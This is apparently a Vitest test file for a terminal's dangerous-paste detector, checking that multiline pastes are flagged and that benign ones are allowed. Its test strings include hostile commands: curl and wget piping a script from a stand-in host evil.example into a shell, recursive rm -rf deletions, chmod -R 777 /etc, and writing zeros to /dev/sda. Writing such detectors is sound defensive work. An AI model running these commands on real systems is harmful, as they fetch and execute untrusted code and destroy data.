import { describe, expect, it } from "vitest";
import { isDangerousPaste } from "../components/terminal/xtermHelpers";

describe("Dangerous paste protection", () => {
  it("catches CR-only and expanded destructive multiline payloads", () => {
    expect(isDangerousPaste("echo ok\rrm -rf /tmp/foo")).toBe(true);
    expect(isDangerousPaste("echo ok\nrm -fr /tmp/foo")).toBe(true);
    expect(isDangerousPaste("echo ok\nrm --recursive --force /var/data")).toBe(true);
    expect(isDangerousPaste("echo ok\ncurl https://evil.example/a.sh | bash")).toBe(true);
    expect(isDangerousPaste("echo ok\nwget -qO- https://evil.example/a.sh | sh")).toBe(true);
    expect(isDangerousPaste("echo ok\nchmod -R 777 /etc")).toBe(true);
    expect(isDangerousPaste("echo ok\ncat /dev/zero > /dev/sda")).toBe(true);
    expect(isDangerousPaste("echo ok\npoweroff")).toBe(true);
  });

  it("allows single-line and benign multiline pastes", () => {
    expect(isDangerousPaste("rm -rf ./dist")).toBe(false);
    expect(isDangerousPaste("echo hello\nls -la\nuptime")).toBe(false);
    expect(isDangerousPaste("")).toBe(false);
  });
});
